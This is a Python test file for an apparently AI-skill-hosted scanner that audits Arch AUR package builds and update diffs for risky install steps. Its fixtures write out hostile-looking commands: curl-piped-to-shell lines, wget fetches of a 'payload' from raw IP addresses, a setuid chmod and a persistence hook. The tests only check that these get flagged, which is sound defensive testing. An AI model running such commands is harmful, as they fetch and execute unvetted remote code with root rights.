"""pre-install-audit: offline tests of the scanner, AUR diff audit and CLI (no network, nothing executed)."""

import io
import subprocess
import sys
from pathlib import Path

import pytest

scripts = (
    Path(__file__).resolve().parents[2]
    / "src/personal_os_setup/config/chezmoi/dot_claude/skills/pre-install-audit/scripts"
)
script = scripts / "audit.py"
sys.path.insert(0, str(scripts))

from audit_lib import aur, core, report, updates  # noqa: E402


def run(tmp_path, name, text):
    (tmp_path / name).write_text(text)
    findings, files = core.scan_tree(tmp_path)
    return core.verdict(core.collapse(findings)), {f.rule for f in findings}, files


def test_clean_pkgbuild_is_ok(tmp_path):
    verdict, rules, files = run(
        tmp_path,
        "PKGBUILD",
        "pkgname=x\nsource=('https://github.com/a/b/archive/v1.tar.gz')\nsha256sums=('abc')\n"
        'package() {\n  install -Dm755 x "$pkgdir/usr/bin/x"\n}\n',
    )
    assert verdict == "OK" and not rules and files == ["PKGBUILD"]


def test_pipe_to_shell_is_avoid(tmp_path):
    verdict, rules, _ = run(
        tmp_path, "install.sh", "curl -fsSL https://example.org/x | sudo bash\n"
    )
    assert verdict == "AVOID" and "pipe-to-shell" in rules


def test_raw_ip_is_avoid(tmp_path):
    verdict, rules, _ = run(tmp_path, "install.sh", "wget http://1.2.3.4/payload\n")
    assert verdict == "AVOID" and "raw-ip-url" in rules


def test_checksum_skip_and_unusual_host_need_review(tmp_path):
    verdict, rules, _ = run(
        tmp_path,
        "PKGBUILD",
        "source=('https://files.example.net/x.tar.gz')\nsha256sums=('SKIP')\n",
    )
    assert verdict == "REVIEW" and {"checksum-skip", "unusual-source"} <= rules


def test_persistence_and_setuid_need_review(tmp_path):
    verdict, rules, _ = run(
        tmp_path,
        "foo.install",
        "post_install() {\n  chmod u+s /usr/bin/foo\n  systemctl enable foo.service\n}\n",
    )
    assert verdict == "REVIEW" and {"setuid", "persistence"} <= rules


def test_commented_line_ignored(tmp_path):
    verdict, _, _ = run(tmp_path, "install.sh", "# eval $(foo)\n")
    assert verdict == "OK"


def test_non_hook_file_only_hard_rules(tmp_path):
    (tmp_path / "README.md").write_text("run sudo foo and curl x\n")
    findings, _ = core.scan_tree(tmp_path)
    assert findings == []


def test_collapse_repeats(tmp_path):
    _, _, _ = run(tmp_path, "install.sh", "sudo a\nsudo b\nsudo c\n")
    findings, _ = core.scan_tree(tmp_path)
    out = core.collapse(findings)
    assert len([f for f in out if f.rule == "sudo"]) == 1
    assert "(+2 more)" in next(f for f in out if f.rule == "sudo").msg


# --- updates mode: diff audit against a local git repo standing in for the AUR ---

PKGBUILD_V1 = (
    "pkgname=foo\npkgver=1.0\npkgrel=1\n"
    "source=('https://github.com/a/foo/archive/v1.0.tar.gz')\nsha256sums=('abc')\n"
    'package() {\n  sudo true\n  install -Dm755 foo "$pkgdir/usr/bin/foo"\n}\n'
)


def srcinfo(ver, rel="1", extra=""):
    return f"pkgbase = foo\n\tpkgver = {ver}\n\tpkgrel = {rel}\n{extra}\npkgname = foo\n"


def commit(repo, author, files):
    for name, text in files.items():
        (repo / name).write_text(text)
    subprocess.run(["git", "-C", repo, "add", "-A"], check=True)
    subprocess.run(
        [
            "git",
            "-C",
            repo,
            "-c",
            f"user.name={author}",
            "-c",
            "user.email=x@y",
            "-c",
            "commit.gpgsign=false",
            "commit",
            "-qm",
            "up",
        ],
        check=True,
    )


@pytest.fixture
def aur_repo(tmp_path, monkeypatch):
    repo = tmp_path / "remote"
    repo.mkdir()
    subprocess.run(["git", "init", "-q", repo], check=True)
    commit(repo, "alice", {"PKGBUILD": PKGBUILD_V1, ".SRCINFO": srcinfo("1.0")})
    monkeypatch.setattr(aur, "git_url", lambda r: str(repo))
    monkeypatch.setattr(aur, "install_date", lambda n, v: None)
    work = tmp_path / "work"
    work.mkdir()
    return repo, work


RECORDS = {
    "foo": {
        "Name": "foo",
        "PackageBase": "foo",
        "Maintainer": "alice",
        "CoMaintainers": [],
        "NumVotes": 100,
        "Popularity": 1.0,
        "FirstSubmitted": 0,
        "LastModified": 0,
        "URL": "https://github.com/a/foo",
        "OutOfDate": None,
    }
}


def update(work, old="1.0-1", new="1.1-1", names=("foo",)):
    _, findings, _ = aur.audit_update("foo", list(names), old, new, RECORDS["foo"], work)
    return {f.rule for f in findings}


def test_parse_updates_paru_and_pasted_formats():
    text = (
        "==> AUR Packages:\n"
        "logi-wheel               0.43.2-1              ->  0.43.3-1\n"
        "\x1b[1mmpv-uosc-git\x1b[0m  5.13.0.r4.g4f64806-1  ->  latest-commit\n"
        ":: Proceed with installation? [Y/n]\n"
    )
    assert [tuple(i.values()) for i in aur.parse_pending(text)] == [
        ("logi-wheel", "0.43.2-1", "0.43.3-1"),
        ("mpv-uosc-git", "5.13.0.r4.g4f64806-1", "latest-commit"),
    ]


def test_srcinfo_version_epoch_and_pkgbase_wins():
    assert aur.srcinfo_version(srcinfo("2.0", extra="\tepoch = 1")) == "1:2.0-1"
    assert (
        aur.srcinfo_version("pkgbase = x\n\tpkgver = 1\n\tpkgrel = 2\npkgname = y\n\tpkgver = 9\n")
        == "1-2"
    )


def test_plain_version_bump_is_clean(aur_repo):
    repo, work = aur_repo
    commit(
        repo, "alice", {"PKGBUILD": PKGBUILD_V1.replace("1.0", "1.1"), ".SRCINFO": srcinfo("1.1")}
    )
    # the pre-existing `sudo` and the bumped URL are not new findings
    assert update(work) == set()


def test_new_risky_line_and_new_author_flagged(aur_repo):
    repo, work = aur_repo
    evil = PKGBUILD_V1.replace("1.0", "1.1").replace(
        "  sudo true\n", "  sudo true\n  curl -s https://x.org/a | sh\n"
    )
    commit(
        repo,
        "mallory",
        {"PKGBUILD": evil, ".SRCINFO": srcinfo("1.1"), "foo.install": "post_install() { :; }\n"},
    )
    assert {"pipe-to-shell", "new-author", "new-hook-file"} <= update(work)


def test_no_baseline_falls_back_to_full_audit(aur_repo):
    _, work = aur_repo
    assert "sudo" in update(work, old="0.1-1")


def test_vcs_package_points_at_upstream_range(aur_repo):
    repo, work = aur_repo
    (repo / ".SRCINFO").write_text(srcinfo("1.0") + "\tsource = git+https://github.com/a/foo.git\n")
    commit(repo, "alice", {})
    _, findings, _ = aur.audit_update(
        "foo", ["foo"], "r132.0f711de-1", "latest-commit", RECORDS["foo"], work
    )
    vcs = next(f for f in findings if f.rule == "vcs-upstream")
    assert vcs.text == "https://github.com/a/foo/compare/0f711de...HEAD"


def test_empty_repo_is_an_error_not_a_verdict(tmp_path):
    empty = tmp_path / "empty"
    subprocess.run(["git", "init", "-q", empty], check=True)
    with pytest.raises(core.AuditError):
        core.clone(str(empty), tmp_path / "dest")


def test_cli_error_exits_3(tmp_path):
    r = subprocess.run(
        [sys.executable, script, "path", str(tmp_path / "missing")], capture_output=True, text=True
    )
    assert r.returncode == 3 and "did not run" in r.stderr


def test_parse_updates_drops_repo_packages_and_reads_menu_lines():
    text = (
        "==> Repo Packages:\n"
        "linux  6.1-1 -> 6.2-1\n"
        "==> AUR Packages:\n"
        "vesktop 1.7.0-1 -> 1.7.2-1\n"
        "2  aur/nuvio-desktop-bin  0.1.38alpha-1  ->  0.1.39alpha-1\n"
        "1  extra/firefox  140-1  ->  141-1\n"
    )
    assert [tuple(i.values()) for i in aur.parse_pending(text)] == [
        ("vesktop", "1.7.0-1", "1.7.2-1"),
        ("nuvio-desktop-bin", "0.1.38alpha-1", "0.1.39alpha-1"),
    ]


def test_avoid_is_never_diffed_away(aur_repo):
    repo, work = aur_repo
    v1 = PKGBUILD_V1 + "prepare() {\n  wget https://1.2.3.4/a\n}\n"
    commit(repo, "alice", {"PKGBUILD": v1, ".SRCINFO": srcinfo("1.0", "2")})
    commit(
        repo, "alice", {"PKGBUILD": v1.replace("1.2.3.4", "6.6.6.6"), ".SRCINFO": srcinfo("1.1")}
    )
    assert "raw-ip-url" in update(work, old="1.0-2")


def test_non_utf8_file_does_not_crash(aur_repo):
    repo, work = aur_repo
    (repo / "icon.bin").write_bytes(b"\xff\xfe\x00binary")
    commit(
        repo, "alice", {"PKGBUILD": PKGBUILD_V1.replace("1.0", "1.1"), ".SRCINFO": srcinfo("1.1")}
    )
    assert update(work) == set()


def test_only_official_packages_is_ok(monkeypatch):
    monkeypatch.setattr(aur, "rpc_info", lambda names: {})
    monkeypatch.setattr(aur, "is_official", lambda n: True)
    monkeypatch.setattr(sys, "stdin", io.StringIO("linux 6.1-1 -> 6.2-1\n"))
    code, text = updates.run("aur", "-", False, report)
    assert code == 0 and "Skipped (official repo" in text


def test_aur_split_packages_grouped_by_pkgbase(monkeypatch):
    rec = dict(RECORDS["foo"], PackageBase="drv")
    monkeypatch.setattr(aur, "rpc_info", lambda names: {n: dict(rec, Name=n) for n in names})
    groups, done, skipped = aur.prepare(
        [{"name": n, "old": "1-1", "new": "2-1"} for n in ("drv-gui", "drv-dkms")]
    )
    assert [(g["base"], g["names"]) for g in groups] == [("drv", ["drv-gui", "drv-dkms"])]
    assert aur.git_url(groups[0]["record"]) == "https://aur.archlinux.org/drv.git"


def test_one_broken_package_does_not_hide_the_others(monkeypatch):
    class Fake:
        NAME = "fake"

        @staticmethod
        def parse_pending(text):
            return [
                {"name": "good", "old": "1", "new": "2"},
                {"name": "bad", "old": "1", "new": "2"},
            ]

        @staticmethod
        def audit_group(g, tmp):
            if g["base"] == "bad":
                raise RuntimeError("boom")
            return [], [], []

        @staticmethod
        def install_hint(items):
            return ["fake upgrade " + " ".join(n for i in items for n in i["names"])]

    monkeypatch.setitem(updates.MANAGERS, "fake", Fake)
    monkeypatch.setattr(sys, "stdin", io.StringIO(""))
    code, text = updates.run("fake", "-", False, report)
    assert code == 3
    assert "ERROR    bad" in text and "OK       good" in text
    assert "Suggested (not run): fake upgrade good" in text


def test_unexpected_crash_exits_3(tmp_path):
    code = (
        "import runpy,sys; sys.argv=['audit.py','path',sys.argv[1]];"
        "import pathlib; pathlib.Path.rglob=lambda *a: 1/0;"
        f"runpy.run_path({str(script)!r}, run_name='__main__')"
    )
    r = subprocess.run([sys.executable, "-c", code, str(tmp_path)], capture_output=True, text=True)
    assert r.returncode == 3 and "ZeroDivisionError" in r.stderr


def test_usage_error_exits_3_not_avoid():
    r = subprocess.run([sys.executable, script, "npm"], capture_output=True, text=True)
    assert r.returncode == 3 and "needs a target" in r.stderr
